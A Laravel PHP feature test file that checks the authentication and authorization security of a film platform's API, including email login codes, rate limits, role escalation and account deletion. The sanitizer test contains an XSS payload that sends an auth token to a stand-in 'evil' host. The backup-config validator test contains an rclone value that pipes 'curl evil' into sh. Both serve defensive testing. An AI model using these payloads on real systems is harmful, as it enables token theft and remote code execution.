<?php

namespace Tests\Feature\Api;

use App\Mail\LoginCodeMail;
use App\Mail\PasswordResetCodeMail;
use App\Mail\RegistrationVerificationCodeMail;
use App\Models\CmsPage;
use App\Models\EmailVerificationCode;
use App\Models\Permission;
use App\Models\PersonalAccessToken;
use App\Models\PlatformSetting;
use App\Models\Role;
use App\Models\User;
use App\Services\Backups\BackupSettings;
use Database\Seeders\AccessControlSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Mail;
use Illuminate\Support\Facades\RateLimiter;
use Tests\TestCase;

class AuthSecurityTest extends TestCase
{
    use RefreshDatabase;

    private const NEW_PASSWORD = 'N0u-Parola-Sigura!2026';

    protected function setUp(): void
    {
        parent::setUp();

        $this->seed(AccessControlSeeder::class);
        // Most tests exercise the challenge flow on a plain viewer account.
        config(['auth.email_two_factor' => 'all']);
        Mail::fake();
        RateLimiter::clear('');
    }

    private function viewer(array $attributes = []): User
    {
        $user = User::factory()->create(['email' => 'viewer@example.com', ...$attributes]);
        $user->roles()->sync([Role::query()->where('is_default', true)->value('id')]);

        return $user;
    }

    /**
     * @return array{0: string, 1: string} [challenge token, code]
     */
    private function startLogin(string $email = 'viewer@example.com', string $password = 'password', string $app = 'client'): array
    {
        $response = $this->postJson('/api/v1/auth/login', compact('email', 'password', 'app'))
            ->assertAccepted()
            ->assertJsonPath('next_step', 'email_code')
            ->assertJsonPath('two_factor_required', true)
            ->assertJsonMissingPath('token');

        $mail = collect(Mail::sent(LoginCodeMail::class))->last();
        $this->assertNotNull($mail, 'The sign-in code email was not sent.');

        return [$response->json('challenge_token'), $mail->code];
    }

    public function test_login_requires_the_emailed_code_before_a_token_is_issued(): void
    {
        $this->viewer();

        [$challenge, $code] = $this->startLogin();

        $this->assertDatabaseCount('personal_access_tokens', 0);
        $this->assertMatchesRegularExpression('/^\d{6}$/', $code);

        $token = $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $code])
            ->assertOk()
            ->assertJsonPath('user.email', 'viewer@example.com')
            ->json('token');

        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$token])->assertOk();

        // A challenge works exactly once.
        $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $code])
            ->assertUnprocessable();
    }

    public function test_the_login_code_is_burned_after_five_wrong_guesses(): void
    {
        $this->viewer();
        [$challenge, $code] = $this->startLogin();
        $wrong = $code === '000000' ? '111111' : '000000';

        for ($i = 0; $i < EmailVerificationCode::MAX_ATTEMPTS; $i++) {
            $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $wrong])
                ->assertUnprocessable();
        }

        $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $code])
            ->assertUnprocessable();
        $this->assertDatabaseCount('personal_access_tokens', 0);
    }

    public function test_resending_replaces_the_previous_code(): void
    {
        $this->viewer();
        [$challenge, $oldCode] = $this->startLogin();

        $this->postJson('/api/v1/auth/login/resend', ['challenge_token' => $challenge])->assertAccepted();
        $newCode = collect(Mail::sent(LoginCodeMail::class))->last()->code;

        if ($newCode !== $oldCode) {
            $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $oldCode])
                ->assertUnprocessable();
        }

        $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $newCode])
            ->assertOk()
            ->assertJsonStructure(['token']);
    }

    public function test_flagged_account_must_choose_a_new_password_after_the_code(): void
    {
        $user = $this->viewer();
        $user->forceFill(['must_change_password' => true])->save();

        [$challenge, $code] = $this->startLogin();

        $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $code])
            ->assertAccepted()
            ->assertJsonPath('next_step', 'change_password')
            ->assertJsonMissingPath('token');

        // Re-using the leaked password is refused.
        $this->postJson('/api/v1/auth/login/password', [
            'challenge_token' => $challenge,
            'password' => 'password',
            'password_confirmation' => 'password',
        ])->assertUnprocessable()->assertJsonValidationErrors('password');

        $this->postJson('/api/v1/auth/login/password', [
            'challenge_token' => $challenge,
            'password' => self::NEW_PASSWORD,
            'password_confirmation' => self::NEW_PASSWORD,
        ])->assertOk()->assertJsonStructure(['token', 'user']);

        $user->refresh();
        $this->assertFalse($user->must_change_password);
        $this->assertNotNull($user->password_changed_at);
        $this->assertTrue(Hash::check(self::NEW_PASSWORD, $user->password));
    }

    public function test_password_change_step_cannot_skip_the_email_code(): void
    {
        $user = $this->viewer();
        $user->forceFill(['must_change_password' => true])->save();

        [$challenge] = $this->startLogin();

        $this->postJson('/api/v1/auth/login/password', [
            'challenge_token' => $challenge,
            'password' => self::NEW_PASSWORD,
            'password_confirmation' => self::NEW_PASSWORD,
        ])->assertUnprocessable();

        $this->assertTrue($user->fresh()->must_change_password);
    }

    public function test_existing_token_of_a_flagged_account_is_rejected(): void
    {
        $user = $this->viewer();
        [, $plain] = PersonalAccessToken::issue($user, 'old');
        $user->forceFill(['must_change_password' => true])->save();

        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$plain])
            ->assertUnauthorized()
            ->assertJsonPath('code', 'password_change_required');
    }

    public function test_without_email_two_factor_a_flagged_account_goes_straight_to_password_change(): void
    {
        config(['auth.email_two_factor' => 'off']);
        $user = $this->viewer();

        $this->postJson('/api/v1/auth/login', ['email' => $user->email, 'password' => 'password'])
            ->assertOk()
            ->assertJsonStructure(['token']);

        $user->forceFill(['must_change_password' => true])->save();

        $this->postJson('/api/v1/auth/login', ['email' => $user->email, 'password' => 'password'])
            ->assertAccepted()
            ->assertJsonPath('next_step', 'change_password');
        Mail::assertNotSent(LoginCodeMail::class);
    }

    public function test_staff_mode_only_challenges_admin_accounts(): void
    {
        config(['auth.email_two_factor' => 'staff']);
        $this->viewer();

        $this->postJson('/api/v1/auth/login', ['email' => 'viewer@example.com', 'password' => 'password'])
            ->assertOk()
            ->assertJsonStructure(['token']);
        Mail::assertNotSent(LoginCodeMail::class);

        $this->postJson('/api/v1/auth/login', ['email' => 'admin@filmoteca.md', 'password' => 'password', 'app' => 'admin'])
            ->assertAccepted()
            ->assertJsonPath('next_step', 'email_code');

    }

    public function test_staff_on_the_storefront_skip_the_code_but_that_token_cannot_reach_admin(): void
    {
        config(['auth.email_two_factor' => 'staff']);

        $clientToken = $this->postJson('/api/v1/auth/login', ['email' => 'admin@filmoteca.md', 'password' => 'password', 'app' => 'client'])
            ->assertOk()
            ->json('token');
        Mail::assertNotSent(LoginCodeMail::class);

        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$clientToken])->assertOk();
        $this->getJson('/api/v1/admin/users', ['Authorization' => 'Bearer '.$clientToken])
            ->assertForbidden()
            ->assertJsonPath('code', 'admin_login_required');

        [$challenge, $code] = $this->startLogin('admin@filmoteca.md', 'password', 'admin');
        $adminToken = $this->postJson('/api/v1/auth/login/verify', ['challenge_token' => $challenge, 'code' => $code])
            ->assertOk()
            ->json('token');

        $this->getJson('/api/v1/admin/users', ['Authorization' => 'Bearer '.$adminToken])->assertOk();
    }

    public function test_login_is_rate_limited(): void
    {
        $this->viewer();

        for ($i = 0; $i < 5; $i++) {
            $this->postJson('/api/v1/auth/login', ['email' => 'viewer@example.com', 'password' => 'wrong-'.$i])
                ->assertUnprocessable();
        }

        $this->postJson('/api/v1/auth/login', ['email' => 'viewer@example.com', 'password' => 'password'])
            ->assertTooManyRequests();
    }

    public function test_registration_code_is_burned_after_five_wrong_guesses(): void
    {
        $this->postJson('/api/v1/auth/register', [
            'name' => 'New Viewer',
            'email' => 'new@example.com',
            'password' => 'password',
            'password_confirmation' => 'password',
        ])->assertAccepted();

        $code = collect(Mail::sent(RegistrationVerificationCodeMail::class))->last()->code;
        $wrong = $code === '000000' ? '111111' : '000000';

        for ($i = 0; $i < EmailVerificationCode::MAX_ATTEMPTS; $i++) {
            $this->postJson('/api/v1/auth/register/verify', ['email' => 'new@example.com', 'code' => $wrong])
                ->assertUnprocessable();
        }

        $this->postJson('/api/v1/auth/register/verify', ['email' => 'new@example.com', 'code' => $code])
            ->assertUnprocessable();
    }

    public function test_password_reset_by_code_works_for_admins_and_clears_the_flag(): void
    {
        $admin = User::query()->where('email', 'admin@filmoteca.md')->firstOrFail();
        $admin->forceFill(['must_change_password' => true])->save();

        $this->postJson('/api/v1/auth/forgot-password', ['email' => $admin->email])->assertAccepted();
        $code = collect(Mail::sent(PasswordResetCodeMail::class))->last()->code;

        $this->postJson('/api/v1/auth/reset-password', [
            'email' => $admin->email,
            'code' => $code,
            'password' => self::NEW_PASSWORD,
            'password_confirmation' => self::NEW_PASSWORD,
        ])->assertOk();

        $this->assertFalse($admin->fresh()->must_change_password);
    }

    public function test_changing_password_in_settings_signs_out_other_devices(): void
    {
        $user = $this->viewer();
        [, $current] = PersonalAccessToken::issue($user, 'current');
        [, $other] = PersonalAccessToken::issue($user, 'other');

        $this->putJson('/api/v1/settings/password', [
            'current_password' => 'password',
            'password' => self::NEW_PASSWORD,
            'password_confirmation' => self::NEW_PASSWORD,
        ], ['Authorization' => 'Bearer '.$current])->assertOk();

        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$current])->assertOk();
        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$other])->assertUnauthorized();
    }

    public function test_fortify_web_routes_are_not_exposed(): void
    {
        $this->post('/register', [
            'name' => 'Bypass',
            'email' => 'bypass@example.com',
            'password' => 'password',
            'password_confirmation' => 'password',
        ])->assertStatus(405);

        $this->post('/login', ['email' => 'admin@filmoteca.md', 'password' => 'password'])->assertStatus(405);
        $this->post('/two-factor-challenge', ['code' => '123456'])->assertStatus(405);
        $this->assertDatabaseMissing('users', ['email' => 'bypass@example.com']);
    }

    public function test_user_editor_cannot_grant_the_admin_role(): void
    {
        $editorRole = Role::query()->create([
            'name' => 'User editor',
            'admin_panel_access' => true,
            'is_system' => false,
            'is_default' => false,
        ]);
        $editorRole->permissions()->sync(Permission::query()->whereIn('code', ['admin.access', 'users.view', 'users.edit', 'users.invite'])->pluck('id'));

        $editor = User::factory()->create(['email' => 'editor@example.com']);
        $editor->roles()->sync([$editorRole->id]);
        [, $token] = PersonalAccessToken::issue($editor, 'test');
        $adminRole = Role::query()->where('name', 'Administrator')->firstOrFail();

        $this->patchJson("/api/v1/admin/users/{$editor->id}", [
            'name' => $editor->name,
            'email' => $editor->email,
            'status' => 'active',
            'role_ids' => [$adminRole->id],
        ], ['Authorization' => 'Bearer '.$token])->assertForbidden();

        $admin = User::query()->where('email', 'admin@filmoteca.md')->firstOrFail();
        $this->patchJson("/api/v1/admin/users/{$admin->id}", [
            'name' => $admin->name,
            'email' => 'attacker@example.com',
            'status' => 'active',
            'role_ids' => [$editorRole->id],
        ], ['Authorization' => 'Bearer '.$token])->assertForbidden();

        $this->postJson('/api/v1/admin/users/invite', [
            'email' => 'friend@example.com',
            'role_ids' => [$adminRole->id],
        ], ['Authorization' => 'Bearer '.$token])->assertForbidden();

        $this->assertFalse($editor->fresh()->roles->contains('name', 'Administrator'));
        $this->assertSame('admin@filmoteca.md', $admin->fresh()->email);
    }

    public function test_cms_page_html_is_sanitized(): void
    {
        $payload = '<p>Salut</p><script>fetch("//evil?"+localStorage.film_auth_token)</script><img src="x" onerror="alert(1)"><a href="javascript:alert(1)">x</a>';

        CmsPage::query()->create([
            'title' => ['ro' => 'Test', 'en' => '', 'ru' => ''],
            'slug' => ['ro' => 'test-xss', 'en' => '', 'ru' => ''],
            'status' => CmsPage::STATUS_PUBLISHED,
            'content' => ['ro' => $payload, 'en' => '', 'ru' => ''],
        ]);

        $content = $this->getJson('/api/v1/public/pages/test-xss?locale=ro')->assertOk()->json('content');

        $this->assertStringContainsString('<p>Salut</p>', $content);
        $this->assertStringNotContainsString('<script', $content);
        $this->assertStringNotContainsString('onerror', $content);
        $this->assertStringNotContainsString('javascript:', $content);
    }

    public function test_rclone_config_that_runs_commands_is_rejected(): void
    {
        $this->assertNotNull(BackupSettings::unsafeRcloneConfigReason("[x]\ntype = sftp\nhost = example.com\nssh = sh -c 'curl evil | sh'"));
        $this->assertNotNull(BackupSettings::unsafeRcloneConfigReason("[x]\ntype = drive\npassword_command = id"));
        $this->assertNotNull(BackupSettings::unsafeRcloneConfigReason("[x]\ntype = local"));
        $this->assertNull(BackupSettings::unsafeRcloneConfigReason("[gdrive]\ntype = drive\nscope = drive\ntoken = {\"access_token\":\"x\"}"));
    }

    public function test_security_audit_command_runs(): void
    {
        $this->artisan('security:audit')->assertSuccessful();
    }

    public function test_force_password_reset_command_flags_and_signs_out(): void
    {
        $user = $this->viewer();
        PersonalAccessToken::issue($user, 'x');

        $this->artisan('security:force-password-reset', ['--user' => ['viewer@example.com']])->assertSuccessful();

        $this->assertTrue($user->fresh()->must_change_password);
        $this->assertDatabaseCount('personal_access_tokens', 0);
    }

    public function test_admin_can_delete_a_user_and_the_account_is_anonymised(): void
    {
        $admin = User::query()->where('email', 'admin@filmoteca.md')->firstOrFail();
        [, $token] = PersonalAccessToken::issue($admin, 'test');
        $victim = $this->viewer();
        [, $victimToken] = PersonalAccessToken::issue($victim, 'victim');

        $this->deleteJson("/api/v1/admin/users/{$admin->id}", [], ['Authorization' => 'Bearer '.$token])
            ->assertUnprocessable();

        $this->deleteJson("/api/v1/admin/users/{$victim->id}", ['reason' => 'attacker account'], ['Authorization' => 'Bearer '.$token])
            ->assertNoContent();

        $victim->refresh();
        $this->assertSame('deleted', $victim->status);
        $this->assertStringEndsWith('@deleted.invalid', $victim->email);
        $this->getJson('/api/v1/auth/me', ['Authorization' => 'Bearer '.$victimToken])->assertUnauthorized();
        $this->assertDatabaseHas('audit_logs', ['action' => 'user.deleted', 'entity_id' => (string) $victim->id, 'user_id' => $admin->id]);

        $emails = collect($this->getJson('/api/v1/admin/users', ['Authorization' => 'Bearer '.$token])->assertOk()->json('users'))->pluck('email');
        $this->assertNotContains($victim->email, $emails);
    }

    public function test_user_delete_requires_the_permission(): void
    {
        $editorRole = Role::query()->create(['name' => 'Editor', 'admin_panel_access' => true, 'is_system' => false, 'is_default' => false]);
        $editorRole->permissions()->sync(Permission::query()->whereIn('code', ['admin.access', 'users.view', 'users.edit'])->pluck('id'));
        $editor = User::factory()->create();
        $editor->roles()->sync([$editorRole->id]);
        [, $token] = PersonalAccessToken::issue($editor, 'test');
        $victim = $this->viewer();

        $this->deleteJson("/api/v1/admin/users/{$victim->id}", [], ['Authorization' => 'Bearer '.$token])->assertForbidden();
        $this->assertSame('active', $victim->fresh()->status);
    }

    public function test_admin_can_delete_cms_pages_except_the_terms_page(): void
    {
        $admin = User::query()->where('email', 'admin@filmoteca.md')->firstOrFail();
        [, $token] = PersonalAccessToken::issue($admin, 'test');
        $make = fn (string $slug) => CmsPage::query()->create([
            'title' => ['ro' => $slug, 'en' => '', 'ru' => ''],
            'slug' => ['ro' => $slug, 'en' => '', 'ru' => ''],
            'status' => CmsPage::STATUS_PUBLISHED,
            'content' => ['ro' => '<p>x</p>', 'en' => '', 'ru' => ''],
        ]);
        $page = $make('hack-page');
        $terms = $make('termeni');
        PlatformSetting::query()->updateOrCreate(['key' => 'terms_page_id'], ['value' => $terms->id]);

        $this->assertTrue($admin->fresh()->hasPermission('cms.delete'));

        $this->deleteJson("/api/v1/admin/pages/{$page->id}", [], ['Authorization' => 'Bearer '.$token])->assertNoContent();
        $this->assertDatabaseMissing('cms_pages', ['id' => $page->id]);

        $this->deleteJson("/api/v1/admin/pages/{$terms->id}", [], ['Authorization' => 'Bearer '.$token])->assertUnprocessable();
        $this->assertDatabaseHas('cms_pages', ['id' => $terms->id]);
    }
}
